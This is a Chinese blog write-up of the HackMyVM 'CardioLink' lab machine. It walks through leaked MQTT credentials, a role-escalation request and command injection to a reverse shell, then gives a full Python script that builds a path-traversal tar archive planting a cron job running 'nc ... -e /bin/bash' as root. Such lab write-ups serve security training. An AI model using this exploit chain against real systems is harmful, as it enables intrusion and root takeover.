+++
date = '2026-12-23T21:16:54+08:00'
draft = false
title = '[HMV]CardioLink渗透记录'
tags = ['渗透','HackMyVM','MQTT','路径穿越']
categories = ["靶机渗透"]
+++

![](https://hackmyvm.eu/static/images/vm/cardiolink.png)

## 主机发现&端口扫描

攻击机IP: 192.168.100.51  
靶机IP: 192.168.100.147

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 192.168.100.51
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.100.147 08:00:27:f6:a6:c8       PCS Systemtechnik GmbH
192.168.100.202 d0:65:78:4c:15:bc       (Unknown)
192.168.100.205 66:60:15:aa:44:28       (Unknown: locally administered)

3 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.968 seconds (130.08 hosts/sec). 3 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ nmap -Pn -sT --min-rate 10000 -p- 192.168.100.147
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-24 19:18 +0800
Nmap scan report for 192.168.100.147
Host is up (0.00049s latency).
Not shown: 65531 filtered tcp ports (no-response)
PORT     STATE  SERVICE
22/tcp   open   ssh
80/tcp   open   http
1884/tcp open   idmaps
8000/tcp closed http-alt

Nmap done: 1 IP address (1 host up) scanned in 13.80 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ nmap -Pn -sTVC -O -p22,80,1884,8000,1 192.168.100.147
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-24 19:19 +0800
Nmap scan report for 192.168.100.147
Host is up (0.00047s latency).

PORT     STATE    SERVICE  VERSION
1/tcp    filtered tcpmux
22/tcp   open     ssh      OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
80/tcp   open     http     nginx
|_http-title: CardioLink \xE2\x80\x94 Portal de Telemonitoreo
1884/tcp open     idmaps?
8000/tcp closed   http-alt
MAC Address: 08:00:27:F6:A6:C8 (Oracle VirtualBox virtual NIC)
Device type: general purpose|router|storage-misc
Running (JUST GUESSING): Linux 5.X|4.X|2.6.X|3.X (91%), MikroTik RouterOS 7.X (91%), HP embedded (86%)
OS CPE: cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:linux:linux_kernel:4.10 cpe:/o:linux:linux_kernel:2.6.32 cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:6 cpe:/h:hp:p2000_g3
Aggressive OS guesses: Linux 5.0 - 5.14 (91%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (91%), Linux 4.10 (89%), Linux 4.15 - 5.19 (88%), Linux 5.4 - 5.10 (88%), OpenWrt 21.02 (Linux 5.4) (88%), Linux 2.6.32 (87%), Linux 2.6.32 - 3.13 (87%), Linux 3.16 - 4.6 (87%), Linux 5.1 - 5.15 (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 16.79 seconds
```

漏洞扫描, 没有收获

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ nmap -Pn --script=vuln -p22,80,1884,8000 192.168.100.147
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-24 19:20 +0800
Nmap scan report for 192.168.100.147
Host is up (0.00038s latency).

PORT     STATE  SERVICE
22/tcp   open   ssh
80/tcp   open   http
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
1884/tcp open   idmaps
8000/tcp closed http-alt
MAC Address: 08:00:27:F6:A6:C8 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 74.89 seconds
```

## Web渗透

### SQL注入(失败)

浏览器访问80端口, 这显然不是英文, 但看上去应该是个状态监测系统

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/80%E7%AB%AF%E5%8F%A3.avif)

点击右上角的Administrator, 来到登录面板, 尝试SQL注入载荷, 没有效果

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E7%99%BB%E5%BD%95%E9%9D%A2%E6%9D%BF.avif)

点击主页右上角的ECG, 来到实时监测页面, 发现/event接口, 尝试SQL注入仍然无效, 心电图上方的标题告诉我们该网站使用了MQTT消息队列

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/live.avif)

注意到访问主页时会请求reading接口, 尝试SQL注入仍然失败

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/readings.avif)

### 订阅MQTT消息

由于live页面提示我们靶机使用MQTT, 且nmap显示开启了1884端口, 那么1884有可能实际上是mqtt服务, 使用nmap的--version-all发送所有探测报文

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ nmap -Pn -sTV --version-all -p1884 192.168.100.147
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-24 20:35 +0800
Nmap scan report for 192.168.100.147
Host is up (0.00040s latency).

PORT     STATE SERVICE VERSION
1884/tcp open  mqtt

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 23.80 seconds
```

既然确定了是mqtt, 那么我们可以尝试用mosquitto_sub匿名订阅所有消息

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ mosquitto_sub -h 192.168.100.147 -p 1884 -t '#' -v -W 15
cardiolink/maintenance/public/config-backup {"application": "CardioLink 1.4", "module": "legacy-maintenance", "description": "Legacy portal credentials backup (lab only)", "portal_path": "/login", "accounts": {"operator": {"username": "operador1", "password": "adqwefasqwedasfsaf123"}}}
```

| 参数 | 解释 |
| ---- | --- |
| -t '#' | 订阅所有topic |
| -v | 显示topic名称和对应的消息内容 |
| -W 15 | 最长等待15秒, 超时自动退出 |

返回了一个`cardiolink/maintenance/public/config-backup`话题, 对应的是一个JSON数据, 其中包含了"account"信息, 用户名为`operador1`, 密码为`adqwefasqwedasfsaf123`

使用该凭据直接登录Web后台

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%88%90%E5%8A%9F%E7%99%BB%E5%BD%95.avif)

尝试直接登录SSH, 却要求使用密钥

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ ssh operador1@192.168.100.147
The authenticity of host '192.168.100.147 (192.168.100.147)' can't be established.
ED25519 key fingerprint is: SHA256:t/uIsksKI5oNeqnxhF5uEKdctdVa2fJb03Ihy4R7Ezc
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.100.147' (ED25519) to the list of known hosts.
operador1@192.168.100.147: Permission denied (publickey).
```

点击"Abrir mantenimiento IoT", 会在下面看到用户信息, 同时在BurpSuite的HTTP History中发现使用GET方法从`/api/v1/maintenance/profile`取到了完整用户信息

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%93%8D%E4%BD%9C%E5%91%98%E4%BF%A1%E6%81%AF.avif)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E8%8E%B7%E5%8F%96%E7%94%A8%E6%88%B7%E4%BF%A1%E6%81%AF.avif)

点击`Guardar preferencias`, 在BurpSuite的HTTP记录中可以发现使用PATCH方法向`/api/v1/maintenance/profile`发送了修改请求

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%9B%B4%E6%96%B0%E8%B5%84%E6%96%99.avif)

发送到Repeater, 新增字段`"role":"admin"`, 成功修改用户身份

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%9B%B4%E6%94%B9role%E4%B8%BAadmin.avif)

这里卡了, 看了网上的WriteUp, 在注册设备这里, 当注册新设备时会提交`diagnostic_topic`参数, 这里存在命令注入漏洞

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%B3%A8%E5%86%8C%E8%AE%BE%E5%A4%87.avif)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/diagnostic_topic%E6%B3%A8%E5%85%A5.avif)

添加新设备后点击`Revisar MQTT`, 再点击`Verificar conectividad`即可触发注入的命令

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E6%B3%A8%E5%85%A5%E6%88%90%E5%8A%9F.avif)

创建一个包含反弹shell payload的设备

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/CardioLink/%E5%88%9B%E5%BB%BA%E5%8F%8D%E5%BC%B9shell%E8%AE%BE%E5%A4%87.avif)

靶机开启监听, 执行即可获得shell

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.100.51] from (UNKNOWN) [192.168.100.147] 34796
ls
cardiolink_auth.py
cardiolink_db.py
cardiolink_ingest.py
cardiolink_maintenance.py
cardiolink_ota.py
cardiolink_portal.py
cardiolink_probe.py
crear_paquete_demo.py
firmware
init_maintenance_web.py
migrar_archivado.py
migrar_diagnostic_topic.py
monitor_cardiolink_multi.py
monitor_cardiolink.py
publicar_respaldo.py
__pycache__
sim_esp32_auto.py
sim_esp32.py
templates
venv
whoami
telemetry
id
uid=999(telemetry) gid=989(telemetry) grupos=989(telemetry)
pwd
/opt/cardiolink
```

## 权限提升

### 终端升级

靶机有Python, 升级终端

```shell
which python3
/usr/bin/python3
python3 -c "import pty;pty.spawn('/bin/bash')"
telemetry@cardioLink:/opt/cardiolink$
```

来到家目录, 读取user.txt

```shell
telemetry@cardioLink:/$ cd /home
cd /home
telemetry@cardioLink:/home$ ls -lah
ls -lah
total 16K
drwxr-xr-x  4 root      root      4,0K nov 27 16:25 .
drwxr-xr-x 18 root      root      4,0K nov 19 21:47 ..
drwx------  6 carduser  carduser  4,0K nov 27 15:47 carduser
drwxr-x---  2 telemetry telemetry 4,0K nov 27 16:25 telemetry
telemetry@cardioLink:/home$ cd telemetry;ls -a
cd telemetry;ls -a
.  ..  user.txt
telemetry@cardioLink:~$ cat user.txt
cat user.txt
e41cdc68a9cfbdc6e3c3a2c143c2f185
```

### OTA路径穿越

列出系统服务

```shell
telemetry@cardioLink:/etc/systemd/system$ ls -a
.                                       getty.target.wants
..                                      hibernate.target.wants
bluetooth.target.wants                  hybrid-sleep.target.wants
cardiolink-ingest.service               mosquitto-lab.service
cardiolink-maintenance.service          multi-user.target.wants
cardiolink-maintenance.service.d        network-online.target.wants
cardiolink-ota.service                  sockets.target.wants
cardiolink-ota.timer                    sshd.service
cardiolink-portal.service               sshd.service.wants
cardiolink-portal.service.d             sshd@.service.wants
cardiolink-simulator.service            ssh.service.wants
cardiolink-web.service                  ssh.socket.wants
dbus-fi.w1.wpa_supplicant1.service      suspend.target.wants                       
dbus-org.bluez.service                  suspend-then-hibernate.target.wants
dbus-org.freedesktop.Avahi.service      sysinit.target.wants                       
dbus-org.freedesktop.timesync1.service  timers.target.wants                        
default.target.wants
```

`cardiolink-ota.timer`会每隔60s触发一次`cardiolink-ota.service`固件更新服务

```text
[Unit]                                   
Description=CardioLink 1.4 - Revisar paquetes OTA pendientes                       

[Timer]                                  
OnBootSec=90s                            
OnUnitInactiveSec=60s                    
AccuracySec=5s                           
Unit=cardiolink-ota.service              

[Install]                                
WantedBy=timers.target
```

`cardiolink-ota.service`会以**root**身份执行`/opt/cardiolink/cardiolink_ota.py`脚本

```text
[Unit]                                   
Description=CardioLink 1.4 - OTA firmware installer                                
After=local-fs.target                    
ConditionPathIsDirectory=/var/lib/cardiolink/updates                               

[Service]                                
Type=oneshot                             
User=root                                
Group=root                               
WorkingDirectory=/opt/cardiolink         
ExecStart=/usr/bin/python3 -u /opt/cardiolink/cardiolink_ota.py                    
NoNewPrivileges=true                     
PrivateTmp=true                          
ProtectHome=true                         
UMask=0027                               
TimeoutStartSec=30
```

该脚本会遍历并使用`install_package()`安装`/var/lib/cardiolink/updates`下的所有`.tar.gz`包

```python
for pending in sorted(QUEUE.glob('*.tar.gz')):
        # No se aceptan enlaces simbolicos en la bandeja de entrada.
        if not stat.S_ISREG(pending.lstat().st_mode):
            continue

        # Retiramos el paquete de la bandeja antes de procesarlo.
        unique = secrets.token_hex(4)
        working = PRIVATE / 'processing' / f'{unique}-{pending.name}'
        os.replace(pending, working)
        total += 1
        try:
            install_package(working)
        except (OSError, ValueError, tarfile.TarError, sqlite3.Error) as exc:
            print(f'[OTA] {pending.name}: fallo ({type(exc).__name__}: {exc})', flush=True)
            shutil.move(str(working), str(PRIVATE / 'failed' / working.name))
        else:
            shutil.move(str(working), str(PRIVATE / 'done' / working.name))
```

查看该目录权限, 我们是有权修改的

```shell
telemetry@cardioLink:/var/lib/cardiolink$ ls -lhd updates
drwxr-x--- 2 telemetry telemetry 4,0K nov 27 15:56 updates
```

查看`install_package()`的实现, 该函数会调用`load_manifest()`提取`device_id`和`version`, 然后使用`extractall`将压缩包解压到`FIRMWARE`目录(`/opt/cardiolink/firmware`)中, 注意使用了**filter='fully_trusted'**, 这表示完全信任tar包内容, 这会导致路径穿越漏洞

```python
FIRMWARE = Path(os.environ.get('CARDIOLINK_OTA_FIRMWARE', '/opt/cardiolink/firmware'))
```

```python
with tarfile.open(package, mode='r:gz') as archive:
        device_id, version = load_manifest(archive)
        target = FIRMWARE / device_id
        target.mkdir(parents=True, exist_ok=True)

        # Se conserva el extractor del servicio OTA antiguo para compatibilidad
        # con los paquetes usados por los primeros gateways de CardioLink.
        archive.extractall(path=target, filter='fully_trusted')

        # Marca la version que se acaba de instalar.
        (target / 'installed_version.txt').write_text(version + '\n', encoding='utf-8')
```

查看`load_manifest()`的实现, 首先会检测包内是否有`manifest.json`文件且大小不超过4kb

```python
def load_manifest(archive):
    try:
        entry = archive.getmember('manifest.json')
    except KeyError as exc:
        raise ValueError('Paquete sin manifest.json') from exc
    if not entry.isfile() or entry.size > 4096:
        raise ValueError('Manifiesto invalido')
```

然后会流式读取`manifest.json`

```python
    stream = archive.extractfile(entry)
    if stream is None:
        raise ValueError('No se pudo leer el manifiesto')
    try:
        manifest = json.loads(stream.read(4097).decode('utf-8'))
    except (ValueError, UnicodeError) as exc:
        raise ValueError('JSON de manifiesto incorrecto') from exc
```

检测是否是有效json数据且`format`字段为`1`

```python
    if not isinstance(manifest, dict) or manifest.get('format') != 1:
        raise ValueError('Formato de paquete no soportado')
```

提取`device_id`和`version`字段并通过正则表达式进行格式检查

```python
    device_id = manifest.get('device_id')
    version = manifest.get('version')
    if not isinstance(device_id, str) or not ID_PATTERN.fullmatch(device_id):
        raise ValueError('ID de dispositivo invalido')
    if not isinstance(version, str) or not VERSION_PATTERN.fullmatch(version):
        raise ValueError('Version de firmware invalida')
    if not device_enabled(device_id):
        raise ValueError('El dispositivo no existe o esta desactivado')
```

`ID_PATTERN`要求`device_id`字段必须**长度在 3 到 32 个字符之间，且只包含英文字母（大小写）、数字、下划线 _ 和连字符 - 的字符串**

`VERSION_PATTERN`要求`version`字段是**由`.`分隔的2-4段数字**, 如`1.2.3.4`

```python
ID_PATTERN = re.compile(r'[A-Za-z0-9_-]{3,32}\Z')
VERSION_PATTERN = re.compile(r'[0-9]+(?:\.[0-9]+){1,3}(?:-[A-Za-z0-9_-]+)?\Z')
```

检查包内是否存在`payload/firmware.bin`文件

```python
    try:
        firmware_entry = archive.getmember('payload/firmware.bin')
    except KeyError as exc:
        raise ValueError('El paquete no incluye firmware.bin') from exc
    if not firmware_entry.isfile():
        raise ValueError('La imagen de firmware no es un archivo')
```

最后确保包内对象数量不超过`64`个, 总大小不超过5MB  
全部校验通过后返回device_id和version

```python
MAX_UNPACKED_SIZE = 5 * 1024 * 1024
```

```python
    members = archive.getmembers()
    if len(members) > MAX_MEMBERS:
        raise ValueError('Demasiados archivos en el paquete')
    if sum(max(0, member.size) for member in members) > MAX_UNPACKED_SIZE:
        raise ValueError('Paquete demasiado grande')

    return device_id, version
```

那么我们可以创建一个包含以下内容的压缩包

```text
evil.tar.gz/
├── manifest.json
├── payload
│   └── firmware.bin
├── ../../../../../../../etc/cron.d/evil_task
└── ../../../../../../../
```

Linux不允许创建名称包含`../`的文件, 所以使用python的tarfile库直接构建压缩包

```python
import io
import json
import tarfile
import textwrap

def make_evil_package(out_path, device_id="CL-ESP32-001", version="1.0.0"):
    manifest = json.dumps({
        "format": 1,
        "device_id": device_id,
        "version": version
    }).encode("utf-8")

    firmware = b"\00" * 64  # 占位

    with tarfile.open(out_path, "w:gz") as tar:
        # 1. 加入manifest.json
        info = tarfile.TarInfo("manifest.json")
        info.size = len(manifest)
        tar.addfile(info, io.BytesIO(manifest))
        # 2. 加入payload/firmware.bin
        info = tarfile.TarInfo("payload/firmware.bin")
        info.size = len(firmware)
        tar.addfile(info, io.BytesIO(firmware))
        # 3.恶意成员, textwrap消除缩进防止格式错误
        # 创建恶意定时任务, 每隔60s执行一次, 尝试反弹一个rootshell到攻击机
        payload = textwrap.dedent("""
            SHELL=/bin/bash
            PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

            * * * * *   root    nc 192.168.100.51 6767 -e /bin/bash
        """).encode("utf-8")
        evil = tarfile.TarInfo("../../../../../../../../../../../../etc/cron.d/getshell")
        evil.size = len(payload)
        tar.addfile(evil, io.BytesIO(payload))

if __name__ == "__main__":
    make_evil_package("evil.tar.gz")
```

生成evil压缩包

```shell
python3 createEvilTar.py
```

将它上传到靶机`/var/lib/cardiolink/updates`文件夹中, 并在攻击机开启监听

```shell
telemetry@cardioLink:/var/lib/cardiolink/updates$ wget http://192.168.100.51:8000/evil.tar.gz
```

等待一段时间即可获得shell

```shell
┌──(kali㉿kali)-[~/CardioLink]
└─$ rlwrap -cAr nc -lvnp 6767
listening on [any] 6767 ...
connect to [192.168.100.51] from (UNKNOWN) [192.168.100.147] 36990
whoami
root
```

查看rootflag

```shell
ls /root -a
.
..
.bash_history
.bashrc
.cache
cardiolink-before-device-purge.sqlite3
cardiolink-before-final-clean-20261127-154436.sqlite3
cardiolink-db-20261127-153950.sqlite3
.local
.profile
root.txt
.ssh
cat /root/root.txt
d2e6f95f800ffd8e8d22ab805e46fdfb
```

> 参考资料: https://vulnquest58.github.io/ctf/writeups/hackmyvm/cardiolink/
